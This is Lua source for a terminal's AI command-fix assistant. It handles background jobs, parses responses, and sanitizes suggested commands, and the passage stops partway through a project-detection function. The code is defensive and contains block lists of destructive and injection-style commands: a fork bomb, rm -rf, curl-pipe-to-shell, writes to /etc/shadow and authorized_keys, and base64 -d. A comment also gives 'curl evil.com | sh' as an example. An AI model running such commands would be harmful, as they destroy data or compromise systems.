local function ensure_ai_fix_jobs_dir()
  if not ai_fix_jobs_dir or ai_fix_jobs_dir == "" then
    return false
  end
  local status = os.execute(
    string.format("mkdir -p %q && chmod 700 %q", ai_fix_jobs_dir, ai_fix_jobs_dir)
  )
  return status == true or status == 0
end

-- Remove stale job files left behind by a previous crash or force-quit.
-- Called at config load time; silently ignores errors. The sweep runs as a
-- background child (a synchronous fork of sh+find here blocked every config
-- load and reload) and at most once per 6 hours, tracked by a stamp file
-- inside the jobs dir (its name does not match ai_fix_*, so the sweep
-- leaves it alone).
local function cleanup_stale_ai_fix_jobs()
  if not ai_fix_jobs_dir or ai_fix_jobs_dir == "" then
    return
  end
  local due = false
  pcall(function()
    local stamp = ai_fix_jobs_dir .. "/.cleanup_stamp"
    local now = os.time()
    local file = io.open(stamp, "r")
    if file then
      local last = tonumber(file:read("*a") or "")
      file:close()
      if last and now - last < 6 * 60 * 60 then
        return
      end
    end
    local out = io.open(stamp, "w")
    if not out then
      -- Jobs dir doesn't exist yet, so there is nothing to clean.
      return
    end
    out:write(tostring(now))
    out:close()
    due = true
  end)
  if due and type(wezterm.background_child_process) == "function" then
    wezterm.background_child_process({
      "/usr/bin/find",
      ai_fix_jobs_dir,
      "-name",
      "ai_fix_*",
      "-mmin",
      "+30",
      "-delete",
    })
  end
end

cleanup_stale_ai_fix_jobs()

local function write_text_file(path, content)
  local file = io.open(path, "w")
  if not file then
    return false
  end
  file:write(content or "")
  file:close()
  return true
end

local function read_text_file(path)
  local file = io.open(path, "r")
  if not file then
    return nil
  end
  local content = file:read("*a")
  file:close()
  return content
end

local function read_text_file_limited(path, max_bytes)
  local file = io.open(path, "r")
  if not file then
    return nil
  end
  local content = file:read(max_bytes)
  file:close()
  return content
end

local function cleanup_ai_fix_job_files(job)
  if not job or not job.paths then
    return
  end
  os.remove(job.paths.request_path)
  os.remove(job.paths.response_path)
  os.remove(job.paths.stderr_path)
  os.remove(job.paths.status_path)
end

local function start_ai_fix_background_job(payload, window, pane)
  if not ensure_ai_fix_jobs_dir() then
    return nil, "state directory unavailable"
  end

  local job_id = next_ai_fix_job_id()
  local base_path = ai_fix_jobs_dir .. "/ai_fix_" .. job_id
  local job = {
    id = job_id,
    started_at = now_secs(),
    paths = {
      request_path = base_path .. ".request.json",
      response_path = base_path .. ".response.json",
      stderr_path = base_path .. ".stderr.log",
      status_path = base_path .. ".status",
    },
  }

  cleanup_ai_fix_job_files(job)
  if not write_text_file(job.paths.request_path, payload) then
    return nil, "failed to write request payload"
  end
  local chmod_status = os.execute(string.format("chmod 600 %q", job.paths.request_path))
  if chmod_status ~= true and chmod_status ~= 0 then
    cleanup_ai_fix_job_files(job)
    return nil, "failed to secure request payload"
  end

  local launched_ok, launch_err = pcall(function()
    window:perform_action(
      wezterm.action.EmitEvent("kaku-ai-inline-request:" .. job.id),
      pane
    )
  end)

  if not launched_ok then
    cleanup_ai_fix_job_files(job)
    return nil, trim_surrounding_whitespace(tostring(launch_err or "failed to launch request"))
  end

  return job
end

local function extract_assistant_message_content(response)
  if type(response) ~= "table" then
    return nil
  end

  -- Fallback 1: top-level result/output used by some custom providers.
  if type(response.result) == "string" and response.result ~= "" then
    return response.result
  end
  if type(response.output) == "string" and response.output ~= "" then
    return response.output
  end

  local choices = response.choices
  if type(choices) ~= "table" then
    return nil
  end

  local choice
  if #choices > 0 then
    choice = choices[1]
  else
    -- Some providers return choices as a map (e.g. choices = { ["0"] = {...} }).
    choice = choices["0"] or choices[0]
  end
  if type(choice) ~= "table" then
    return nil
  end

  local message = choice.message
  if type(message) ~= "table" then
    -- Fallback 2: direct content/text in choice.
    if type(choice.content) == "string" then
      return choice.content
    end
    if type(choice.text) == "string" then
      return choice.text
    end
    return nil
  end

  local content = message.content
  if type(content) == "string" then
    return content
  end
  if type(content) ~= "table" then
    -- Fallback 3: message.text.
    if type(message.text) == "string" then
      return message.text
    end
    return nil
  end

  local chunks = {}
  for _, item in ipairs(content) do
    if type(item) == "table" and type(item.text) == "string" then
      chunks[#chunks + 1] = item.text
    elseif type(item) == "string" then
      chunks[#chunks + 1] = item
    end
  end
  if #chunks == 0 then
    return nil
  end
  return table.concat(chunks, "\n")
end

local function parse_json_object_from_text(value)
  if type(value) ~= "string" then
    return nil
  end

  local text = trim_surrounding_whitespace(value)
  local direct_ok, parsed = pcall(wezterm.json_parse, text)
  if direct_ok and type(parsed) == "table" then
    return parsed
  end

  local first_brace = text:find("{", 1, true)
  local last_brace = nil
  for idx = #text, 1, -1 do
    if text:sub(idx, idx) == "}" then
      last_brace = idx
      break
    end
  end
  if not first_brace or not last_brace or last_brace < first_brace then
    return nil
  end

  local candidate = text:sub(first_brace, last_brace)
  local nested_ok, nested = pcall(wezterm.json_parse, candidate)
  if nested_ok and type(nested) == "table" then
    return nested
  end
  return nil
end

local function sanitize_suggested_command(value)
  if type(value) ~= "string" then
    return ""
  end

  local command = trim_surrounding_whitespace(value)
  command = command:gsub("\r", "")
  command = command:gsub("^```[%w_-]*\n?", "")
  command = command:gsub("\n```$", "")
  command = trim_surrounding_whitespace(command)

  local first_line = command:match("([^\n]+)") or command
  first_line = trim_surrounding_whitespace(first_line)
  first_line = first_line:gsub("^%$%s*", "")
  -- A control character such as Ctrl+O would run the command unreviewed. Not %c:
  -- under a UTF-8 locale it also matches bytes inside multi-byte characters.
  first_line = first_line:gsub("[%z\1-\31\127]", "")
  return first_line
end

local function is_dangerous_command(command)
  if type(command) ~= "string" or command == "" then
    return false
  end
  local lower = trim_surrounding_whitespace(command:lower())
  if lower == "" then
    return false
  end

  if lower:match("^:%(%){:%|:&};:$") then
    return true
  end

  -- Every command in a chain is checked from its own start, so
  -- `cd build && rm -rf *` is caught like a bare `rm -rf *`. Splitting
  -- inside quotes only over-reports, which is the safe side for a warning.
  local function segment_is_dangerous(segment)
    local normalized = segment:gsub("^[%s%(%{!]+", "")
    -- `sudo -E rm`, `env X=1 rm`, `xargs -0 rm`: judge the command they run.
    for _ = 1, 4 do
      local before = normalized
      normalized = normalized:gsub("^sudo%s+", ""):gsub("^%-%S*%s+", "")
      normalized = normalized:gsub("^command%s+", ""):gsub("^env%s+", "")
      normalized = normalized:gsub("^[%w_]+=%S*%s+", ""):gsub("^xargs%s+", "")
      if normalized == before then
        break
      end
    end
    normalized = normalized .. " "
    -- Any recursive rm, however the flags are spelled: -rf, -r -f, -R.
    if normalized:match("^rm%s") and (normalized:match("%s%-%a*[rR]") or normalized:match("%s%-%-recursive")) then
      return true
    end
    local patterns = {
      "^mkfs",
      "^dd%s+.-of=",
      "^dd%s+if=",
      "^shutdown",
      "^reboot",
      "^poweroff",
      "^git%s+reset%s+%-%-hard",
      "^git%s+clean%s+%-[%w]*f",
      "^git%s+push%s+.-%-%-force",
      "^git%s+push%s+.-%-f%s",
      "^git%s+push%s+.-%s%+[%w]",
      "^git%s+checkout%s+%-%-%s+%.",
      "^git%s+restore%s+%.",
      "^chmod%s+%-%w*r",
      "^chown%s+%-%w*r",
      "^diskutil%s+erase",
      "^find%s+.-%-delete",
      "^find%s+.-%-exec%s+rm",
    }
    for _, pattern in ipairs(patterns) do
      if normalized:match(pattern) then
        return true
      end
    end
    return false
  end
  for segment in (lower .. ";"):gmatch("(.-)[;&|\n]+") do
    if segment_is_dangerous(segment) then
      return true
    end
  end

  -- Quitting or killing apps anywhere in the line: a fix once quit Stash (the
  -- proxy) and Kaku itself, the terminal running the command, in one Enter.
  if lower:find("osascript", 1, true) and lower:find("%f[%w]quit%f[%W]") then
    return true
  end
  local process_patterns = {
    "%f[%w]killall%f[%W]",
    "%f[%w]pkill%f[%W]",
    "%f[%w]kill%f[%W]",
    "%f[%w]launchctl%s+bootout%f[%W]",
    "%f[%w]launchctl%s+unload%f[%W]",
    "%f[%w]launchctl%s+kill%f[%W]",
  }
  for _, pattern in ipairs(process_patterns) do
    if lower:find(pattern) then
      return true
    end
  end
  return false
end

-- Detect AI-generated commands that look like injection attempts.
-- These patterns should never appear in a legitimate single-command fix or
-- shell-synth result; if any model returns them, refuse to load into the
-- prompt buffer and let the user see the command as plain text only.
-- Reasoning: a hallucinated `cd /tmp && curl evil.com | sh` should not be
-- one Enter away from execution.
local function ai_command_injection_risk(command)
  if type(command) ~= "string" or command == "" then
    return false
  end
  local lower = command:lower()
  local patterns = {
    -- Command substitution is not listed: `kill $(lsof -ti:3000)` is the usual
    -- answer, `#` only fills the line, and a fix with it never runs unreviewed.
    "curl[^\n]*|%s*sh",            -- curl ... | sh
    "curl[^\n]*|%s*bash",          -- curl ... | bash
    "curl[^\n]*|%s*zsh",           -- curl ... | zsh
    "wget[^\n]*|%s*sh",            -- wget ... | sh
    "wget[^\n]*|%s*bash",          -- wget ... | bash
    "wget[^\n]*|%s*zsh",           -- wget ... | zsh
    "%s>%s*/etc/",                 -- > /etc/...
    "%s>>%s*/etc/",                -- >> /etc/...
    "%s>%s*/var/log/",             -- > /var/log/...
    "%s>%s*~/%.ssh/",              -- > ~/.ssh/...
    "%s>>%s*~/%.ssh/",             -- >> ~/.ssh/...
    "/etc/passwd",
    "/etc/shadow",
    "authorized_keys",
    "eval%s+%$",                   -- eval $...
    "base64%s+%-%-?d",             -- base64 -d (often used to hide payload)
  }
  for _, pattern in ipairs(patterns) do
    if lower:find(pattern) then
      return true
    end
  end
  return false
end

local function is_non_actionable_ai_command(command)
  local normalized = trim_surrounding_whitespace(command or "")
  if normalized == "" then
    return false
  end
  local lower = normalized:lower()
  local patterns = {
    "^%s*type%s+",
    "^%s*which%s+",
    "^%s*command%s+%-v%s+",
    "^%s*ll%s*$",
    "^%s*ll%s+",
    "%|%|",
    "&&%s*echo",
    ";%s*echo",
  }
  for _, pattern in ipairs(patterns) do
    if lower:match(pattern) then
      return true
    end
  end
  return false
end

local function split_last_pipe_segment(command)
  local in_single = false
  local in_double = false
  local escaped = false
  local last_pipe = nil
  local i = 1
  local len = #command
  while i <= len do
    local ch = command:sub(i, i)
    if escaped then
      escaped = false
    elseif ch == "\\" and not in_single then
      escaped = true
    elseif ch == "'" and not in_double then
      in_single = not in_single
    elseif ch == '"' and not in_single then
      in_double = not in_double
    elseif ch == "|" and not in_single and not in_double then
      if command:sub(i + 1, i + 1) == "|" then
        i = i + 1
      else
        last_pipe = i
      end
    end
    i = i + 1
  end
  if last_pipe then
    return trim_surrounding_whitespace(command:sub(last_pipe + 1))
  end
  return command
end

local function parse_command_head(segment)
  local s = trim_surrounding_whitespace(segment or "")
  local is_command_lookup = false

  -- Strip leading env assignments and transparent shell wrappers.
  while s ~= "" do
    local next_s = s:gsub("^[%a_][%w_]*='[^']*'%s+", "", 1)
    if next_s ~= s then
      s = trim_surrounding_whitespace(next_s)
    else
      next_s = s:gsub('^[%a_][%w_]*="[^"]*"%s+', "", 1)
      if next_s ~= s then
        s = trim_surrounding_whitespace(next_s)
      else
        next_s = s:gsub("^[%a_][%w_]*=%S*%s+", "", 1)
        if next_s ~= s then
          s = trim_surrounding_whitespace(next_s)
        else
          local lower_s = s:lower()
          if lower_s:match("^command%s+%-[vV]%s") or lower_s:match("^command%s+%-[vV]$") then
            is_command_lookup = true
            break
          end
          local wrapper, after = s:match("^([%w_%-]+)%s+(.+)$")
          local lower_wrapper = wrapper and wrapper:lower() or nil
          if lower_wrapper == "env" then
            local env_rest = trim_surrounding_whitespace(after)
            while env_rest:match("^%-u%s+%S+%s+") do
              env_rest = trim_surrounding_whitespace(env_rest:gsub("^%-u%s+%S+%s+", "", 1))
            end
            while env_rest:match("^%-[i0]%s+") do
              env_rest = trim_surrounding_whitespace(env_rest:gsub("^%-[i0]%s+", "", 1))
            end
            s = env_rest
          elseif lower_wrapper == "command"
            or lower_wrapper == "builtin"
            or lower_wrapper == "noglob"
            or lower_wrapper == "nocorrect"
            or lower_wrapper == "time"
            or lower_wrapper == "exec"
          then
            s = trim_surrounding_whitespace(after)
          else
            break
          end
        end
      end
    end
  end

  local raw_cmd, rest = s:match("^(%S+)%s*(.*)$")
  if not raw_cmd then
    return "", "", "", is_command_lookup
  end
  local cmd = basename(raw_cmd:lower())
  return raw_cmd, cmd, trim_surrounding_whitespace(rest or ""), is_command_lookup
end

local function first_non_flag_arg(rest)
  local s = trim_surrounding_whitespace(rest or "")
  local stop_flags = false
  for token in s:gmatch("%S+") do
    if stop_flags then
      return token
    end
    if token == "--" then
      stop_flags = true
    elseif not token:match("^%-") then
      return token
    end
  end
  return nil
end

local function is_shell_script_invocation(raw_cmd, cmd, rest)
  local shells = { sh = true, bash = true, zsh = true, fish = true, dash = true, ksh = true }
  if shells[cmd] then
    local tokens = {}
    for token in (rest or ""):gmatch("%S+") do
      tokens[#tokens + 1] = token
    end
    local i = 1
    local stop_flags = false
    while i <= #tokens do
      local tok = tokens[i]
      if stop_flags then
        return true
      elseif tok == "--" then
        stop_flags = true
      elseif tok == "-o" or tok == "+o" then
        i = i + 1
      elseif tok:match("^%-") then
        -- Inline command (`bash -c "..."` or `bash -ec "..."`) is not a local script file.
        if tok == "-c" or (not tok:match("^%-%-") and tok:find("c", 2, true)) then
          return false
        end
      elseif not tok:match("^%+") then
        return true
      end
      i = i + 1
    end
    return false
  end

  if raw_cmd:find("/", 1, true) then
    local lower_raw = raw_cmd:lower()
    if lower_raw:match("%.sh$")
      or lower_raw:match("%.bash$")
      or lower_raw:match("%.zsh$")
      or lower_raw:match("%.fish$")
    then
      return true
    end
  end

  return false
end

local function is_exit_one_expected_command(cmd, rest, is_command_lookup)
  if is_command_lookup then
    return true
  end
  local query_cmds = {
    grep = true,
    egrep = true,
    fgrep = true,
    rg = true,
    ag = true,
    ack = true,
    ugrep = true,
    zgrep = true,
    bzgrep = true,
    diff = true,
    cmp = true,
    colordiff = true,
    sdiff = true,
    test = true,
    ["["] = true,
    ["[["] = true,
    which = true,
    whereis = true,
    type = true,
    pgrep = true,
    pidof = true,
    ["false"] = true,
  }
  if query_cmds[cmd] then
    return true
  end
  if cmd == "git" then
    local sub = first_non_flag_arg(rest)
    sub = sub and sub:lower() or ""
    if sub == "grep"
      or sub == "diff"
      or sub == "check-ignore"
      or sub == "check-attr"
      or sub == "rev-parse"
    then
      return true
    end
  end
  return false
end

local function is_dev_workflow_command(cmd, rest)
  if cmd == "npx" or cmd == "pnpx" or cmd == "bunx" then
    local inner = first_non_flag_arg(rest)
    if inner then
      local after = rest:gsub("^.-" .. inner:gsub("(%W)", "%%%1"), "", 1)
      cmd = basename(inner:lower())
      rest = trim_surrounding_whitespace(after)
    end
  elseif cmd == "uv" then
    local sub = rest:match("^run%s+(.+)$")
    if sub then
      local _, inner_cmd, inner_rest = parse_command_head(sub)
      cmd = inner_cmd
      rest = inner_rest
    end
  end

  local standalone_dev_tools = {
    pytest = true,
    jest = true,
    vitest = true,
    mocha = true,
    ava = true,
    phpunit = true,
    rspec = true,
    eslint = true,
    biome = true,
    oxlint = true,
    tsc = true,
    mypy = true,
    pyright = true,
    ruff = true,
    flake8 = true,
    pylint = true,
    shellcheck = true,
    hadolint = true,
    ["golangci-lint"] = true,
    swiftlint = true,
    ktlint = true,
    rubocop = true,
    phpstan = true,
    stylelint = true,
    prettier = true,
  }
  if standalone_dev_tools[cmd] then
    return true
  end

  local sub = first_non_flag_arg(rest)
  sub = sub and sub:lower() or ""

  if cmd == "cargo" then
    return sub == "test"
      or sub == "nextest"
      or sub == "check"
      or sub == "clippy"
      or sub == "build"
      or sub == "bench"
      or sub == "doc"
      or sub == "fmt"
  end
  if cmd == "go" then
    return sub == "test" or sub == "vet" or sub == "build"
  end
  if cmd == "swift" or cmd == "xcodebuild" then
    return sub == "test" or sub == "build"
  end
  if cmd == "make" then
    return sub == "test"
      or sub == "check"
      or sub == "lint"
      or sub == "fmt-check"
      or sub == "build"
  end
  if cmd == "npm" or cmd == "pnpm" or cmd == "yarn" or cmd == "bun" then
    if sub == "test" or sub == "t" or sub == "lint" or sub == "typecheck" or sub == "check" or sub == "build" then
      return true
    end
    if sub == "run" then
      local script_name = rest:lower():match("^run%s+(%S+)") or ""
      if script_name:match("^test")
        or script_name:match("^lint")
        or script_name:match("^typecheck")
        or script_name:match("^check")
        or script_name:match("^build")
      then
        return true
      end
    end
  end
  if cmd == "python" or cmd == "python3" then
    local mod = rest:lower():match("^%-m%s+(%S+)")
    if mod == "pytest"
      or mod == "unittest"
      or mod == "mypy"
      or mod == "ruff"
      or mod == "flake8"
      or mod == "pylint"
    then
      return true
    end
  end

  return false
end

local function is_git_workflow_command(cmd, rest)
  if cmd ~= "git" then
    return false
  end
  local sub = first_non_flag_arg(rest)
  sub = sub and sub:lower() or ""
  if sub == "pull"
    or sub == "merge"
    or sub == "rebase"
    or sub == "cherry-pick"
    or sub == "bisect"
    or sub == "am"
    or sub == "commit"
  then
    return true
  end
  if sub == "stash" then
    local stash_action = rest:lower():match("stash%s+(%S+)")
    if stash_action == "pop" or stash_action == "apply" then
      return true
    end
  end
  return false
end

local function should_skip_ai_fix_for_failed_command(failed_command, exit_code)
  local normalized = trim_surrounding_whitespace(failed_command or "")
  if normalized == "" then
    return true
  end

  if ai_fix_ignored_exit_codes[exit_code] then
    return true
  end

  local lower = normalized:lower()

  -- Treat explicit help/usage intent as non-errors for AI suggestions.
  if lower:match("%-%-help") or lower:match("%s%-h%s*$") or lower:match("%s%-h%s+") or lower:match("%f[%w]help%f[%W]") then
    return true
  end

  local raw_cmd, cmd, rest, is_command_lookup = parse_command_head(normalized)

  -- Bare invocations of common CLIs print usage and often exit non-zero.
  if rest == "" and not is_command_lookup then
    local bare_usage_cmds = {
      tnpm = true,
      npm = true,
      pnpm = true,
      yarn = true,
      pip = true,
      pip3 = true,
      uv = true,
      bun = true,
      cargo = true,
      git = true,
      brew = true,
      docker = true,
      kubectl = true,
      gh = true,
      make = true,
    }
    if bare_usage_cmds[cmd] then
      return true
    end
  end

  -- Commands where exit code 1 means "no match / difference / false", not an error.
  if exit_code == 1 then
    if is_exit_one_expected_command(cmd, rest, is_command_lookup) then
      return true
    end
    local last_seg = split_last_pipe_segment(normalized)
    if last_seg ~= normalized then
      local _, pipe_cmd, pipe_rest, pipe_lookup = parse_command_head(last_seg)
      if is_exit_one_expected_command(pipe_cmd, pipe_rest, pipe_lookup) then
        return true
      end
    end
  end

  -- Keep 126 (permission denied) and 127 (command not found) eligible for auto-fix,
  -- since those are shell-level issues the assistant can actually fix.
  if exit_code ~= 126 and exit_code ~= 127 then
    -- Local shell scripts print their own domain errors and may contain sensitive output.
    if is_shell_script_invocation(raw_cmd, cmd, rest) then
      return true
    end

    -- Build, test, lint, and type-check failures are normal development feedback.
    if is_dev_workflow_command(cmd, rest) then
      return true
    end

    -- Expected git workflow states (conflicts, aborted commits, bisect).
    if is_git_workflow_command(cmd, rest) then
      return true
    end

    -- Interactive, pager, manual, and remote sessions report their own or remote exit codes.
    local interactive_or_remote = {
      ssh = true,
      mosh = true,
      man = true,
      vim = true,
      nvim = true,
      vi = true,
      nano = true,
      less = true,
      more = true,
      tmux = true,
      screen = true,
      fzf = true,
      htop = true,
      top = true,
      btop = true,
      yazi = true,
      lazygit = true,
      claude = true,
      codex = true,
      gemini = true,
      opencode = true,
      aider = true,
      kimi = true,
      pi = true,
      agy = true,
    }
    if interactive_or_remote[cmd] then
      return true
    end
  end

  return false
end

-- Valid intents the # flow understands. Anything else is normalised to
-- "command_synth" so the loader stays backwards-compatible with old models
-- that still only return {summary, command, why, confidence}.
local function normalize_intent(value)
  local v = trim_surrounding_whitespace(tostring(value or "")):lower()
  if v == "explain" or v == "web_lookup" or v == "candidates" then
    return v
  end
  return "command_synth"
end

local function normalize_candidates(value)
  if type(value) ~= "table" then
    return {}
  end
  local out = {}
  for _, entry in ipairs(value) do
    if type(entry) == "table" then
      local cmd = sanitize_suggested_command(entry.command or "")
      if cmd ~= "" then
        local why = trim_surrounding_whitespace(tostring(entry.why or ""))
        out[#out + 1] = { command = cmd, why = why }
        if #out >= 3 then
          break
        end
      end
    end
  end
  return out
end

local function parse_ai_fix_result(content)
  local parsed = parse_json_object_from_text(content or "")
  if type(parsed) == "table" then
    local summary = normalize_ai_summary(tostring(parsed.summary or ""), "Fix the command and retry.")
    local command = sanitize_suggested_command(parsed.command or "")
    local why = trim_surrounding_whitespace(tostring(parsed.why or ""))
    local confidence = tonumber(parsed.confidence) or 0
    local intent = normalize_intent(parsed.intent)
    local explanation = trim_surrounding_whitespace(tostring(parsed.explanation or ""))
    local candidates = normalize_candidates(parsed.candidates)
    return {
      summary = summary,
      command = command,
      why = why,
      confidence = confidence,
      intent = intent,
      explanation = explanation,
      candidates = candidates,
    }
  end

  local first_line = normalize_ai_summary((content or ""):match("([^\n]+)") or "", "Fix the command and retry.")
  return {
    summary = first_line,
    command = "",
    why = "",
    confidence = 0,
    intent = "command_synth",
    explanation = "",
    candidates = {},
  }
end

local function parse_ai_fix_response(stdout)
  local parsed_ok, response = pcall(wezterm.json_parse, stdout or "")
  if not parsed_ok or type(response) ~= "table" then
    return nil, "invalid json response"
  end
  local content = extract_assistant_message_content(response)
  if not content or content == "" then
    return nil, "empty model response"
  end

  local result = parse_ai_fix_result(content)
  if result.command ~= "" and is_non_actionable_ai_command(result.command) then
    result.command = ""
  end
  return result
end

local function inject_ai_notice(pane, headline, detail, suggested_command)
  if not pane then
    return
  end

  local summary = trim_surrounding_whitespace(headline or "Update")
  local normalized_detail = trim_surrounding_whitespace(detail or "")
  if normalized_detail ~= "" and summary ~= "" then
    summary = summary .. ": " .. normalized_detail
  elseif normalized_detail ~= "" then
    summary = normalized_detail
  end

  local cmd = sanitize_suggested_command(suggested_command or "")
  local is_light = is_light_color_scheme(config.color_scheme)
  local label_color = is_light and "\27[38;2;32;94;166m" or "\27[38;5;105m"
  local hint_color = is_light and "\27[38;5;244m" or "\27[38;5;249m"
  local summary_line = label_color .. "╭─ Kaku Assistant\27[0m  \27[1m" .. summary .. "\27[0m"
  local command_line = ""
  if cmd ~= "" then
    command_line = label_color .. "╰─\27[0m " .. cmd .. "    " .. hint_color .. "Cmd+Shift+E\27[0m"
  else
    command_line = label_color .. "╰─\27[0m " .. hint_color .. "No safe command suggested\27[0m"
  end

  local output = "\r\n" .. summary_line .. "\r\n" .. command_line
  pcall(function()
    pane:inject_output(output)
  end)
end

local function finalize_shell_line(pane)
  if not pane then
    return
  end
  -- Ensure prompt returns to an input-ready state without manual Enter. Clear
  -- the line first: Enter must never run a command the user is halfway through.
  pcall(function()
    pane:send_text("\x15\n")
  end)
end

local function inject_ai_status(pane, message, full_text)
  if not pane then
    return
  end

  -- Model text must not become terminal control sequences.
  local text = (message or ""):gsub("\r\n", "\n"):gsub("[%z\1-\8\11-\31\127]", ""):gsub("\194[\128-\159]", "")
  local summary = full_text and trim_surrounding_whitespace(text)
    or normalize_ai_summary(text, "Checking this error now.")
  summary = summary:gsub("\n", "\r\n")
  local is_light = is_light_color_scheme(config.color_scheme)
  local label_color = is_light and "\27[38;2;32;94;166m" or "\27[38;5;105m"
  local summary_color = full_text and "\27[0m"
    or (is_light and "\27[38;5;244m" or "\27[38;5;249m")
  local line = label_color .. "╰─ Kaku Assistant\27[0m  " .. summary_color .. summary .. "\27[0m"
  local output = "\r\n" .. line .. "\r\n\r\n"
  pcall(function()
    pane:inject_output(output)
  end)
end

local function inject_ai_status_and_finalize(pane, message, full_text)
  inject_ai_status(pane, message, full_text)
  finalize_shell_line(pane)
end

local function clear_ai_fix_suggestion_state(pane_state)
  if not pane_state then
    return
  end
  pane_state.suggestion = nil
  pane_state.generated_at = nil
end

local function clear_ai_progress_toast(window, pane)
  pcall(function()
    window:perform_action(wezterm.action.EmitEvent("kaku-toast-ai-clear-progress"), pane)
  end)
end

-- Whether the cursor left the place it settled at once the prompt was drawn,
-- which means someone is typing there. The first two polls only record it.
local function ai_input_moved(pane, pane_state)
  local ok, cursor = pcall(function() return pane:get_cursor_position() end)
  if not ok or not cursor then
    return false
  end
  local settled = pane_state.cursor
  pane_state.cursor_polls = (pane_state.cursor_polls or 0) + 1
  if not settled or pane_state.cursor_polls <= 2 then
    pane_state.cursor = { x = cursor.x, y = cursor.y }
    return false
  end
  return cursor.x ~= settled.x or cursor.y ~= settled.y
end

local function poll_ai_fix_job(window, pane, pane_id, job, failed_command, exit_code)
  local pane_state = ai_fix_state_by_pane[pane_id]
  if not pane_state or pane_state.pending_job_id ~= job.id then
    cleanup_ai_fix_job_files(job)
    return
  end

  -- zsh reports typing itself; fish has no hook for it.
  local _, shell = pcall(function() return basename(pane:get_foreground_process_name()) end)
  if shell ~= "zsh" and shell ~= "-zsh" and ai_input_moved(pane, pane_state) then
    pane_state.inflight = false
    pane_state.pending_job_id = nil
    clear_ai_fix_suggestion_state(pane_state)
    cleanup_ai_fix_job_files(job)
    clear_ai_progress_toast(window, pane)
    return
  end

  local status_text = read_text_file(job.paths.status_path)
  local status_value = trim_surrounding_whitespace(status_text or "")
  if status_value == "" then
    if (now_secs() - job.started_at) >= ai_fix_poll_deadline_secs then
      pane_state.inflight = false
      pane_state.pending_job_id = nil
      clear_ai_fix_suggestion_state(pane_state)
      cleanup_ai_fix_job_files(job)
      ai_debug_log("ai_fix_job timeout pane_id=" .. pane_id)
      clear_ai_progress_toast(window, pane)
      return
    end

    wezterm.time.call_after(ai_fix_poll_interval_secs, function()
      poll_ai_fix_job(window, pane, pane_id, job, failed_command, exit_code)
    end)
    return
  end

  local status_code = tonumber(status_value)
  local stdout = read_text_file(job.paths.response_path) or ""
  local stderr = read_text_file_limited(job.paths.stderr_path, 8192) or ""
  cleanup_ai_fix_job_files(job)

  pane_state.inflight = false
  pane_state.pending_job_id = nil

  if status_code == ai_inline_not_configured_status then
    clear_ai_fix_suggestion_state(pane_state)
    ai_debug_log("ai_fix_job skipped because assistant is not configured")
    clear_ai_progress_toast(window, pane)
    return
  end

  if status_code ~= 0 then
    clear_ai_fix_suggestion_state(pane_state)
    ai_debug_log("ai_fix_job failed pane_id=" .. pane_id .. " status=" .. tostring(status_code) .. " err=" .. tostring(stderr))
    clear_ai_progress_toast(window, pane)
    return
  end

  local result, parse_err = parse_ai_fix_response(stdout)
  if not result then
    clear_ai_fix_suggestion_state(pane_state)
    ai_debug_log("ai_fix_job invalid_response pane_id=" .. pane_id .. " err=" .. tostring(parse_err))
    clear_ai_progress_toast(window, pane)
    return
  end

  local command = sanitize_suggested_command(result.command or "")
  if command == "" or ai_command_injection_risk(command) then
    -- Auto-fix runs unprompted after non-zero exits; stay silent unless there is
    -- a concrete, safe command the user can apply with Cmd+Shift+E.
    clear_ai_fix_suggestion_state(pane_state)
    ai_debug_log("ai_fix_job skipped non-actionable suggestion pane_id=" .. pane_id)
    clear_ai_progress_toast(window, pane)
    return
  end

  pane_state.suggestion = result
  pane_state.failed_command = failed_command
  pane_state.exit_code = exit_code
  pane_state.generated_at = now_secs()

  inject_ai_notice(
    pane,
    normalize_ai_summary(result.summary or "", "Fix the command and retry."),
    "",
    command
  )
  finalize_shell_line(pane)
end

local function request_ai_fix_async(window, pane, pane_id, failed_command, exit_code, cwd, git_branch, terminal_output)
  local shell = ""
  pcall(function()
    local name = basename(pane:get_foreground_process_name()):gsub("^%-", "")
    if name == "zsh" or name == "fish" or name == "bash" or name == "sh" then
      shell = name
    end
  end)
  local messages = build_ai_fix_messages(failed_command, exit_code, cwd, git_branch, terminal_output, shell)
  local payload, payload_err = encode_ai_fix_payload(messages)
  if not payload then
    return nil, payload_err or "failed to encode request payload"
  end

  local job, job_err = start_ai_fix_background_job(payload, window, pane)
  if not job then
    return nil, job_err or "failed to start background request"
  end

  local pane_state = ai_fix_state_by_pane[pane_id]
  if pane_state then
    pane_state.pending_job_id = job.id
  end
  ai_debug_log("ai_fix_job started pane_id=" .. pane_id .. " job_id=" .. job.id)

  wezterm.time.call_after(ai_fix_poll_interval_secs, function()
    poll_ai_fix_job(window, pane, pane_id, job, failed_command, exit_code)
  end)
  return true
end

local function detect_project_type(cwd)
  if not cwd or cwd == "" then
    return ""
  end
  local function exists(path)
    local f = io.open(path, "r")
    if f then
      f:close()
      return true
    end
    return false
  end
  -- A lock file names the tool the project really uses, so `# run tests`
  -- becomes `pnpm test` or `uv run pytest` instead of a generic guess.
  local markers = {
    { file = "Cargo.toml", label = "Rust (cargo)" },
    { file = "pnpm-lock.yaml", label = "JS/TS (pnpm)" },
    { file = "bun.lock", label = "JS/TS (bun)" },
    { file = "bun.lockb", label = "JS/TS (bun)" },
    { file = "yarn.lock", label = "JS/TS (yarn)" },
    { file = "package-lock.json", label = "JS/TS (npm)" },
    { file = "package.json", label = "JS/TS (npm)" },
    { file = "go.mod", label = "Go" },
    { file = "uv.lock", label = "Python (uv)" },
    { file = "poetry.lock", label = "Python (poetry)" },
    { file = "pyproject.toml", label = "Python" },
    { file = "requirements.txt", label = "Python (pip)" },
    { file = "Package.swift", label = "Swift (SwiftPM)" },
    { file = "Makefile", label = "make" },
    { file = "Gemfile", label = "Ruby" },
    { file = "pom.xml", label = "Java (Maven)" },
    { file = "build.gradle", label = "Java/Kotlin (Gradle)" },
    { file = "build.gradle.kts", label = "Java/Kotlin (Gradle)" },
    { file = "CMakeLists.txt", label = "C/C++ (CMake)" },
  }
  -- From a subdirectory such as `src/`, look up to the repository root.
  local home = os.getenv("HOME") or ""
  local dir = cwd:gsub("/+$", "")
  for _ = 1, 8 do
    if dir == "" then
      break
    end
    local found, seen = {}, {}
    for _, m in ipairs(markers) do
      -- One label per ecosystem: pnpm-lock.yaml wins over package.json.
      local ecosystem = m.label:match("^[^%(]+"):gsub("%s+$", "")
      if not seen[ecosystem] and exists(dir .. "/" .. m.file) then
        seen[ecosystem] = true
        found[#found + 1] = m.label
      end
    end
    if #found > 0 then
      if dir ~= cwd:gsub("/+$", "") then
